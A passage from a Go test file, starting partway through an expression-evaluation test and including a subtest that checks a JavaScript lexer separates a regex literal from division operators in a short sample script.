				t.Fatalf("evalExpr(%q) = %#v, want unresolved value", expr, val)
			}
		})
	}

	t.Run("lexer/regex_vs_division_tokens", func(t *testing.T) {
		toks, truncated := lexJSScript(`({ text: /foo,bar\/[a/}]b/gi.test(s), x: 40 / 2, y: (a + b) / 2 })`)
		if truncated {
			t.Fatalf("unexpected truncation")
		}
		regexCount := 0
		divCount := 0
		for _, tok := range toks {
			if tok.kind == jsTokRegex {
				regexCount++
				if tok.text != `/foo,bar\/[a/}]b/gi` {
					t.Fatalf("unexpected regex token text: %q", tok.text)
				}
			}
			if tok.kind == jsTokPunct && tok.text == "/" {
				divCount++
			}
		}
		if regexCount != 1 || divCount != 2 {
			t.Fatalf("got regexCount=%d divCount=%d, want 1 and 2", regexCount, divCount)
		}
	})
}
